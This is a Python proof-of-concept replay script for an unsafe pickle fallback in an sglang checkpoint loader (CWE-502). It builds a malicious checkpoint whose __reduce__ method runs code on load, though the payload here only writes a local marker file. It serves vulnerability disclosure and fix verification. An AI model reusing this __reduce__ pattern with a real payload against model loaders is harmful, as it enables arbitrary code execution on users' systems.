#!/usr/bin/env python3
"""Sanitized local PoC replay for sglang-2 (GHSA-4h34-5pgw-wqp4, CWE-502).

Derived from the filed finding in cve-hunt-tracker (sglang-magi2-checkpoint-rce).
Models `_torch_load()`: it first tries a weights-only (restricted) unpickler and on
UnpicklingError falls back to full `pickle.loads` (weights_only=False). A malicious
checkpoint's __reduce__ payload executes during model load.

Disclosure-safe payload: the pickle only writes a harmless local marker file
(`pwned.marker`) inside the lab cwd — no shell, no network, no real commands.
On vulnerable logic the test FAILS: the marker exists after loading. Run with
``--check-fixed`` to verify the fallback removal blocks the payload.
"""

from __future__ import annotations

import io
import pickle
import sys
from pathlib import Path


def harmless_marker(marker_path: str) -> None:
    """Harmless canary callable executed by the pickle payload (no side effects beyond a local file)."""
    Path(marker_path).write_text("PWNED", encoding="utf-8")


class MaliciousCheckpoint:
    def __init__(self, marker_path: str) -> None:
        self.marker_path = marker_path

    def __reduce__(self):
        return (harmless_marker, (self.marker_path,))


class _WeightsOnlyUnpickler(pickle.Unpickler):
    """Stand-in for torch.load(..., weights_only=True): rejects arbitrary globals."""

    def find_class(self, module: str, name: str):
        raise pickle.UnpicklingError(f"Weights only load failed: unsupported global {module}.{name}")


def _torch_load(data: bytes, *, patched: bool):
    """Replica of Magi2 loader `_torch_load()`."""
    try:
        return _WeightsOnlyUnpickler(io.BytesIO(data)).load()
    except (pickle.UnpicklingError, AttributeError, EOFError) as exc:
        print(f"weights_only=True rejected payload: UnpicklingError: {exc}")
        if patched:
            raise ValueError(
                "[magi2] Wan2.2_VAE.pth contains non-tensor objects and cannot be loaded safely; "
                "export it as a weights-only checkpoint"
            ) from exc
        # vulnerable fallback: weights_only=False re-enables arbitrary pickle deserialization
        return pickle.loads(data)


def main() -> int:
    patched = "--check-fixed" in sys.argv
    marker = Path("pwned.marker")
    marker.unlink(missing_ok=True)
    data = pickle.dumps(MaliciousCheckpoint(str(marker)))
    raised: ValueError | None = None
    try:
        _torch_load(data, patched=patched)
    except ValueError as exc:
        raised = exc
    exists = marker.exists()
    if raised is not None:
        print(f"_torch_load raised: ValueError: {raised}")
    print(f"marker {marker.name} exists after _torch_load: {exists}")
    marker.unlink(missing_ok=True)
    if exists:
        print("FAILED: RESULT: VULNERABLE - checkpoint pickle payload executed arbitrary code via weights_only=False fallback")
        return 1
    if not patched or raised is None:
        print("FAILED: expected weights-only ValueError with payload blocked")
        return 1
    print("RESULT: BLOCKED - checkpoint payload did not execute; weights_only fallback removed")
    return 0


if __name__ == "__main__":
    sys.exit(main())
